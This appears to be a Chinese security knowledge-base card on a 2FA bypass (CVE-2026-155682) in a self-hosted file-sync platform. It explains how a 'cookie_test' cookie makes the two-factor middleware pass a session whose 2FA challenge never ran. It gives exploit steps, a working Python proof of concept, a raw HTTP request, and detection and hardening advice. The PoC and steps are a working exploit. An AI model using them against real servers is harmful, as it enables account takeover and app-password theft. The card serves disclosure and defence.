---
id: web-generic-auth-2fa-middleware-session-token-not-in-2fa-list-cookie-test
title: 2FA 中间件放行未完成 2FA 的会话：带 cookie_test 触发 createSessionToken 后，needsSecondFactor 见 session token 不在 login_token_2fa 名单即当已通过
type: scenario
domain: web
path: web/generic/auth
technique: two-factor-middleware-session-token-not-in-2fa-list-cookie-test
tags:
- web
- auth
- 2fa-bypass
- middleware
- session
- cookie
- php
- ocs
- cve-2026-155682
cve:
- CVE-2026-155682
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 某自托管文件同步协作平台 Server：< 33.0.11 / < 34.0.6 / < 35.0.3（33.0.11、34.0.6、35.0.3 起修复）
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:20:25+08:00'
  notes: 已对照原文核对：CVE 号、版本区间（< 33.0.11 / < 34.0.6 / < 35.0.3）、机制、步骤与实测输出（含 303/200/303、72 字符应用密码与页面字节数）与原文一致；产品名已匿名化。
url: /docs/web/generic/auth/web-generic-auth-2fa-middleware-session-token-not-in-2fa-list-cookie-test/
draft: false
kb_aliases:
- cookie_test 2FA
- TwoFactorMiddleware 绕过
- needsSecondFactor session token
- login_token_2fa 名单
- supportsCookies cookie_test
- 2FA 中间件放行
- OCS 2FA 绕过
- getapppassword 2FA
---

## 一句话结论

当密码登录已建立会话、但 2FA 挑战从未完成时（例如借助登录名 NUL 字节绕过 `logClientIn()` 的 2FA 闸门），访问经过 AppFramework 的路由（`/ocs/v2.php/*`、`/index.php/*`）会被 `TwoFactorMiddleware::beforeController()` → `needsSecondFactor($user)` 拦住并 303 到 `/login/selectchallenge`；请求只要带上 `Cookie: cookie_test=1`，`logClientIn()` 成功分支里的 `supportsCookies()` 返回 true 并调用 `createSessionToken()` 为该会话创建 token，`needsSecondFactor()` 用 session id 查到 token 后发现它不在 `login_token_2fa` 名单里（`prepareTwoFactorLogin()` 从未执行），就把 `two_factor_auth_passed` 写进会话并返回 false，中间件放行：OCS 200、`/index.php/apps/files/` 200、`/ocs/v2.php/core/getapppassword` 200 签发 72 字符应用密码。不带 `cookie_test` 或带其它 cookie 时 `getToken($sessionId)` 抛异常被吞、函数落到返回 true → 303。

## 原理

- **成功登录分支按 cookie 建 session token**：`logClientIn()` 成功分支里先 `$this->session->set('last-password-confirm', $this->timeFactory->getTime())`，随后 `if ($this->supportsCookies($request)) { $this->createSessionToken($request, $this->getUser()->getUID(), $user, $password); }`。
- **`supportsCookies()` 只认一个 cookie 名**：`if (!is_null($request->getCookie('cookie_test'))) return true; setcookie('cookie_test', 'test', $this->timeFactory->getTime() + 3600); return false;`——请求带名为 `cookie_test` 的 cookie（值不校验）才返回 true；`Cookie: foo=bar` 无效。不带时它只是下发一个 `cookie_test` 响应 cookie 并返回 false。
- **中间件调用链**：`TwoFactorMiddleware::beforeController()`（`core/Middleware/TwoFactorMiddleware.php:50`）在会话已登录且 `$user->isTwoFactorAuthenticated()` 为真时调用 `needsSecondFactor($user)`。
- **`needsSecondFactor()` 的判定（`lib/private/Authentication/TwoFactorAuth/Manager.php:266`）**：会话没有 `SESSION_UID_KEY`（未完成 2FA 挑战）时，先看 `SESSION_UID_DONE === $user->getUID()`；否则 `$sessionId = $this->session->getId(); $token = $this->tokenProvider->getToken($sessionId); $tokenId = $token->getId(); $tokensNeeding2FA = $this->config->getUserKeys($user->getUID(), 'login_token_2fa'); if (!\in_array((string)$tokenId, $tokensNeeding2FA, true)) { $this->session->set(self::SESSION_UID_DONE, $user->getUID()); return false; }`，异常 `InvalidTokenException|SessionNotAvailableException` 被 catch 吞掉后落到函数末尾 `return true`。
- **名单为什么为空**：`login_token_2fa` 名单由 `prepareTwoFactorLogin()` 在真正进入 2FA 挑战时写入；走 NUL 登录名直接建立会话的路径没调用过它，所以 `getUserKeys(...,'login_token_2fa')` 为 0 项（实测 `oc_preferences appid=login_token_2fa rows: 0`）。于是“存在 session token 且不在名单”成立 → 写入 `two_factor_auth_passed` 并返回 false。
- **为什么没 cookie 就 303**：没有 `cookie_test` 时 `createSessionToken()` 不执行，会话没有按 session id 建出的 token，`getToken($sessionId)` 抛 `InvalidTokenException` 被 catch 吞掉，函数返回 true；中间件把请求 303 到 `/login/selectchallenge?redirect_url=...`。
- **实测（35.0.2）**：`GET /ocs/v2.php/cloud/user?format=json`，用户名 `admin\0` 无 cookie → 303 `/login/selectchallenge?...`；带 `Cookie: cookie_test=1` → 200 `ocs:ok id=admin`；带 `Cookie: foo=bar` → 303；`GET /ocs/v2.php/core/getapppassword` + cookie_test → 200，`apppassword=... len=72`；`GET /index.php/apps/files/` + cookie_test → 200（38661 字节），无 cookie → 303。
- **cookie_test 不能单独过 2FA 闸门**：普通 `admin`（未绕过 `logClientIn()` 2FA 闸门）带 cookie_test 的 OCS 请求仍 401，说明该 cookie 只在密码登录已成功建立会话后放行第二层中间件。
- **应用密码绑定原名**：`getAppPassword()` 取 `credentialStore->getLoginCredentials()->getLoginName()`，签发的 `type=1` token `login_name` 记为登录时原名 `admin\0`；后续 Basic 用该应用密码时用户名也必须写 `admin\0`（207/200），写 `admin` 则 401。

## 触发条件

- 已经通过 `logClientIn()` 的主密码校验并建立会话，但该会话没有走 `prepareTwoFactorLogin()` 的 2FA 挑战（典型为登录名 NUL 字节绕过 2FA 闸门，或其它使 2FA 未触发的登录路径）。
- 目标用户 `isTwoFactorAuthenticated()` 为真；访问的路由经过 AppFramework 的 `TwoFactorMiddleware`（OCS `/ocs/v2.php/*`、`/index.php/*`）。
- 请求携带名为 `cookie_test` 的 cookie（值任意；实测 `cookie_test=1`）。
- 该 session token 不在 `login_token_2fa` 名单（未调用 `prepareTwoFactorLogin()` 时默认成立）。

## 利用步骤

1. 先用能绕过 `logClientIn()` 2FA 闸门的凭据登录（见关联卡的登录名 NUL 手法），此时回包里没有 2FA 挑战页。
2. 对 OCS/页面请求加 `Cookie: cookie_test=1` 与 `OCS-APIRequest: true`，例如 `GET /ocs/v2.php/cloud/user?format=json`；观察 200 而不是 303。
3. 若返回 303 到 `/login/selectchallenge`，检查 cookie 名是否精确为 `cookie_test`（`foo=bar` 无效）以及会话是否仍为已登录状态。
4. 带 `cookie_test` 调 `GET /ocs/v2.php/core/getapppassword` 签发应用密码（返回 72 字符）；之后 Basic 用该应用密码、用户名仍写带 NUL 的原登录名。
5. 对照：同一凭据不带 `cookie_test` 应 303；普通 `admin` 登录（2FA 未绕过）带 `cookie_test` 仍 401。

## PoC

```python
import base64, http.client

HOST, PORT = "127.0.0.1", 18180
USER, PW = b"admin\x00", b"AdminPass123!"      # 需先完成能绕过 logClientIn 2FA 闸门的登录

def req(method, path, headers=None):
    h = {"Authorization": "Basic " + base64.b64encode(USER + b":" + PW).decode()}
    h.update(headers or {})
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request(method, path, headers=h)
    r = c.getresponse(); data = r.read(); c.close()
    return r.status, dict(r.getheaders()), data

OCS = {"OCS-APIRequest": "true", "Accept": "application/json"}
print(req("GET", "/ocs/v2.php/cloud/user?format=json", OCS)[0])                   # 303 -> /login/selectchallenge
print(req("GET", "/ocs/v2.php/cloud/user?format=json", {**OCS, "Cookie": "foo=bar"})[0])  # 303
print(req("GET", "/ocs/v2.php/cloud/user?format=json", {**OCS, "Cookie": "cookie_test=1"})[0])  # 200 ocs:ok id=admin
st, _, b = req("GET", "/ocs/v2.php/core/getapppassword", {**OCS, "Cookie": "cookie_test=1"})
print(st, b[:120])                                                               # 200，json 里 data.apppassword 长 72
```

请求头示意（`Authorization` 为 `admin\0:AdminPass123!` 的 base64）：

```
GET /ocs/v2.php/cloud/user?format=json HTTP/1.1
Authorization: Basic YWRtaW4AOkFkbWluUGFzczEyMyE=
Cookie: cookie_test=1
OCS-APIRequest: true
```

## 变体与关联

- 关联：[[web-generic-auth-nul-byte-login-name-2fa-policy-credential-mismatch]]（主链卡：登录名 NUL 使 `isTwoFactorEnforced()` 查空而 `checkPasswordNoLogging()` 去 NUL 验过密码；本卡是其 OCS/页面/应用密码出口所需的中间件放行条件）。
- 变体：`cookie_test` 只影响 `supportsCookies()`/`createSessionToken()` 分支；若该会话已真实完成过 2FA、`prepareTwoFactorLogin()` 已把 session token 写入 `login_token_2fa`，`in_array` 命中会让 `needsSecondFactor()` 返回 true，反而 303——所以“名单为空”是本手法成立的必要条件。
- 类似思路：其他框架在“会话已建立但未完成 2FA”时，若仅凭“session token 存在且不在待挑战名单”判定已通过，也会出现同类放行；审计应检查 `needsSecondFactor` 一类函数的默认返回值与异常处理分支。

## 检测与防御

- **修复**：该中间件逻辑本身不在上游修复 commit 内（上游只改 `checkPasswordNoLogging()` 拒绝含 NUL 登录名）；升级到 33.0.11 / 34.0.6 / 35.0.3 后 NUL 登录无法建立会话，本放行链随主链失效。
- **加固**：`needsSecondFactor()` 在 `getToken($sessionId)` 抛异常时不要落到 `return true` 后仅重定向；对已登录但无 2FA 完成标记、且刚被写入 `SESSION_UID_DONE` 的会话做审计；`supportsCookies()` 不应以客户端可控的任意 cookie 名触发 session token 创建。
- **检测**：查带 `cookie_test` 的 OCS/页面请求与 2FA 完成记录缺失的组合；查 `oc_authtoken` 中 `login_name` 含 `0x00` 的行（见关联卡 SQL）以及 `oc_preferences` 中 `login_token_2fa` 为 0 条而登录成功的会话。
- **测试**：对同一 OCS/页面请求分别带/不带 `cookie_test`、带其它 cookie 名做对照；观察 303 `/login/selectchallenge` 与 200 的差异。
